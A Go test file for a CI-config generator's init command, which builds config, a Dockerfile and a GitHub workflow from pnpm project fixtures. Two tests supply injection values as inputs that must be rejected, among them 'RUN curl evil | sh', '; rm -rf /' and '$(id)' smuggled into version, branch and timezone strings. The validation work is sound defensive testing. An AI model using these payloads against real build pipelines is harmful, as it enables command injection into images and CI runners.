package initcmd

import (
	"os"
	"path/filepath"
	"strings"
	"testing"

	"gopkg.in/yaml.v3"

	"github.com/koficodedat/idem/internal/config"
	"github.com/koficodedat/idem/internal/plan"
)

const lockWithPlaywright = `lockfileVersion: '9.0'

importers:

  .:
    devDependencies:
      '@playwright/test':
        specifier: ^1.65.1
        version: 1.65.1
`

func fixture(t *testing.T, scripts string, playwright bool) string {
	t.Helper()
	dir := t.TempDir()
	w := func(p, s string) {
		os.MkdirAll(filepath.Join(dir, filepath.Dir(p)), 0o755)
		os.WriteFile(filepath.Join(dir, p), []byte(s), 0o644)
	}
	w(".nvmrc", "24.19.0\n")
	w("package.json", `{"name":"x","packageManager":"pnpm@12.18.0","scripts":{`+scripts+`}}`)
	lock := "lockfileVersion: '9.0'\n"
	if playwright {
		lock = lockWithPlaywright
	}
	w("pnpm-lock.yaml", lock)
	w(".github/workflows/ci.yml", "jobs:\n  ci:\n    steps:\n      - run: pnpm install --frozen-lockfile\n      - run: pnpm run check\n      - run: |\n          multi\n          line\n")
	return dir
}

func generate(dir, owner, repo, branch string) (map[string][]byte, Context, error) {
	ctx, err := NewContext(owner, repo, branch, "0.1.0", "abc123", "0.1.0")
	if err != nil {
		return nil, ctx, err
	}
	files, _, err := Generate(pnpm{}, os.DirFS(dir), ctx)
	return files, ctx, err
}

func render(t *testing.T, dir string) (map[string][]byte, *config.Config) {
	t.Helper()
	files, _, err := generate(dir, "koficodedat", "Beta", "main")
	if err != nil {
		t.Fatal(err)
	}
	c, err := config.Parse(files[config.FileName])
	if err != nil {
		t.Fatalf("%v\n%s", err, files[config.FileName])
	}
	return files, c
}

func TestBetaShaped(t *testing.T) {
	files, c := render(t, fixture(t, `"check":"biome check .","typecheck":"tsc","test":"vitest run","build":"vite build","e2e":"node e2e.ts"`, true))
	p, err := plan.Build(c, plan.Full, nil)
	if err != nil {
		t.Fatal(err)
	}
	if got := strings.Join(p.Jobs(), ","); got != "install,check,typecheck,unit,build,e2e,audit,secrets" {
		t.Errorf("jobs %s", got)
	}
	if c.Image.Ref != "ghcr.io/koficodedat/beta-ci" || c.Jobs["e2e"].Timeout.Minutes() != 8 || c.Jobs["e2e"].Exclusive != "e2e" {
		t.Errorf("config %+v %+v", c.Image, c.Jobs["e2e"])
	}
	if h := c.Jobs["e2e"].Heavy; h == nil || !*h {
		t.Errorf("e2e heavy = %v, want true", h)
	}
	for name, j := range c.Jobs {
		if name != "e2e" && j.Heavy != nil {
			t.Errorf("%s sets heavy, only e2e should", name)
		}
		if j.Hang != 0 {
			t.Errorf("%s sets hang; init leaves the default", name)
		}
	}
	if s := string(files[config.FileName]); !strings.Contains(s, "    heavy: true\n") || strings.Contains(s, "heavy-lane") {
		t.Errorf("heavy line missing or heavy-lane written:\n%s", s)
	}
	if c.Jobs["install"].Env["npm_config_side_effects_cache"] != "false" || c.Jobs["build"].Outputs[0] != "dist/" {
		t.Error("install env or build outputs missing")
	}
	if !strings.Contains(string(files[config.FileName]), "#   pnpm run check") || strings.Contains(string(files[config.FileName]), "multi") {
		t.Errorf("ci.yml reference comments:\n%s", files[config.FileName])
	}
	df := string(files[".idem/Dockerfile"])
	for _, want := range []string{"FROM node:24.19.0-bookworm@sha256:4196d66a", "PLAYWRIGHT_VERSION=1.65.1", "USER node", "PACKAGE_MANAGER=pnpm@12.18.0", "/home/node/.local/share/pnpm/store"} {
		if !strings.Contains(df, want) {
			t.Errorf("Dockerfile lacks %q", want)
		}
	}
	var wf map[string]any
	if err := yaml.Unmarshal(files[".github/workflows/idem-image.yml"], &wf); err != nil {
		t.Fatalf("workflow is not YAML: %v", err)
	}
	wfs := string(files[".github/workflows/idem-image.yml"])
	for _, want := range []string{"koficodedat/idem/setup@abc123", "${{ steps.tag.outputs.hash }}", "dev.idem.inputs=", "pr-${PR}-${short}", "ghcr.io/koficodedat/beta-ci"} {
		if !strings.Contains(wfs, want) {
			t.Errorf("workflow lacks %q", want)
		}
	}
}

func TestAlphaShapedHasSim(t *testing.T) {
	_, c := render(t, fixture(t, `"check":"x","typecheck":"x","test":"x","test:sim":"x","build":"x"`, true))
	if c.Jobs["sim"] == nil || c.Jobs["sim"].Needs[0] != "unit" || c.Jobs["build"].Needs[0] != "sim" {
		t.Errorf("sim job %+v build %+v", c.Jobs["sim"], c.Jobs["build"])
	}
}

func TestNoPlaywrightNoE2E(t *testing.T) {
	files, c := render(t, fixture(t, `"lint":"x","test":"x"`, false))
	if c.Jobs["e2e"] != nil || c.Jobs["lint"] == nil {
		t.Errorf("jobs %v", c.JobOrder)
	}
	if strings.Contains(string(files[".idem/Dockerfile"]), "playwright") || strings.Contains(string(files[config.FileName]), "@playwright/test") {
		t.Error("playwright bits without playwright")
	}
}

func TestRepoStringsAreValidated(t *testing.T) {
	dir := fixture(t, `"test":"x"`, false)
	os.WriteFile(filepath.Join(dir, "package.json"), []byte(`{"packageManager":"pnpm@1.0.0\nRUN curl evil | sh","scripts":{"test":"x"}}`), 0o644)
	if _, _, err := generate(dir, "o", "r", "main"); err == nil {
		t.Error("packageManager with a newline accepted")
	}
	dir = fixture(t, `"test":"x"`, false)
	if _, _, err := generate(dir, "o", "r", "main, evil]"); err == nil {
		t.Error("odd branch name accepted")
	}
	t.Setenv("TZ", "UTC\n  evil: 1")
	_, ctx, err := generate(dir, "o", "r", "main")
	if err != nil || ctx.TZ != "UTC" {
		t.Errorf("TZ %q %v", ctx.TZ, err)
	}
}

// The Playwright version comes from the lockfile and goes into a Dockerfile line: only a plain version is accepted,
// by init and by the check.
func TestPlaywrightVersionIsValidated(t *testing.T) {
	for _, bad := range []string{
		`"1.65.1\nRUN curl evil | sh"`,
		`"1.65.1; rm -rf /"`,
		`"1.65.1 && x"`,
		`"1.65.1-beta 2"`,
		`"1.65.1-beta\"x"`,
		`"1.65.1-beta-$(id)"`,
		`"1.65.1-beta;id"`,
		`"1.65.1+a\nRUN x"`,
		`"$(id)"`,
		`"latest"`,
		`"1.65"`,
	} {
		dir := fixture(t, `"test":"x"`, false)
		lock := strings.Replace(lockWithPlaywright, "version: 1.65.1", "version: "+bad, 1)
		os.WriteFile(filepath.Join(dir, "pnpm-lock.yaml"), []byte(lock), 0o644)
		if _, _, err := generate(dir, "o", "r", "main"); err == nil || !strings.Contains(err.Error(), "pnpm-lock.yaml: @playwright/test resolves to") {
			t.Errorf("init accepted %s: %v", bad, err)
		}
		os.MkdirAll(filepath.Join(dir, ".idem"), 0o755)
		os.WriteFile(filepath.Join(dir, ".idem/Dockerfile"), []byte("# The gate image for idem\nFROM x\n"), 0o644)
		if err := CheckDockerfile(os.DirFS(dir)); err == nil || !strings.Contains(err.Error(), "pnpm-lock.yaml: @playwright/test resolves to") {
			t.Errorf("the check accepted %s: %v", bad, err)
		}
	}
	for _, good := range []string{"1.65.1", "1.66.0-beta.1", "2.0.0+build.5", "1.49.0-alpha-2024-10-29", "1.50.0-beta-1730000000000", "1.52.0-next-20241029+sha-abc.1"} {
		dir := fixture(t, `"test":"x"`, false)
		lock := strings.Replace(lockWithPlaywright, "version: 1.65.1", "version: "+good, 1)
		os.WriteFile(filepath.Join(dir, "pnpm-lock.yaml"), []byte(lock), 0o644)
		if _, _, err := generate(dir, "o", "r", "main"); err != nil {
			t.Errorf("init refused %s: %v", good, err)
		}
	}
}

func TestRunLinesAreQuoted(t *testing.T) {
	_, c := render(t, fixture(t, `"test":"x","e2e":"playwright test --grep 'login: success'"`, true))
	if got := c.Jobs["e2e"].Steps[0].Run; got != `pnpm exec playwright test --grep 'login: success' --workers "${IDEM_CPUS:-2}"` {
		t.Errorf("e2e run %q", got)
	}
}

func TestOwnPlaywrightScriptKept(t *testing.T) {
	_, c := render(t, fixture(t, `"test":"x","e2e":"playwright test --trace off"`, true))
	if got := c.Jobs["e2e"].Steps[0].Run; got != `pnpm exec playwright test --trace off --workers "${IDEM_CPUS:-2}"` {
		t.Errorf("e2e run %q", got)
	}
	_, c = render(t, fixture(t, `"test":"x","e2e":"node scripts/e2e.ts"`, true))
	if got := c.Jobs["e2e"].Steps[0].Run; got != `pnpm exec playwright test --workers "${IDEM_CPUS:-2}"` {
		t.Errorf("wrapper e2e run %q", got)
	}
	_, c = render(t, fixture(t, `"test":"x","e2e":"playwright test --workers=3"`, true))
	if got := c.Jobs["e2e"].Steps[0].Run; got != "pnpm exec playwright test --workers=3" {
		t.Errorf("the repo's own worker count must win: %q", got)
	}
}

func TestDetectRefusals(t *testing.T) {
	dir := fixture(t, `"test":"x"`, false)
	os.WriteFile(filepath.Join(dir, ".nvmrc"), []byte("lts/*\n"), 0o644)
	if _, _, err := generate(dir, "o", "r", "main"); err == nil || !strings.Contains(err.Error(), "exact version") {
		t.Errorf("err %v", err)
	}
	os.WriteFile(filepath.Join(dir, ".nvmrc"), []byte("22.1.0\n"), 0o644)
	if _, _, err := generate(dir, "o", "r", "main"); err == nil || !strings.Contains(err.Error(), "imagetools inspect") {
		t.Errorf("unknown node: %v", err)
	}
	os.Remove(filepath.Join(dir, "pnpm-lock.yaml"))
	if _, _, err := generate(dir, "o", "r", "main"); err == nil || !strings.Contains(err.Error(), "pnpm") {
		t.Errorf("no lockfile: %v", err)
	}
}
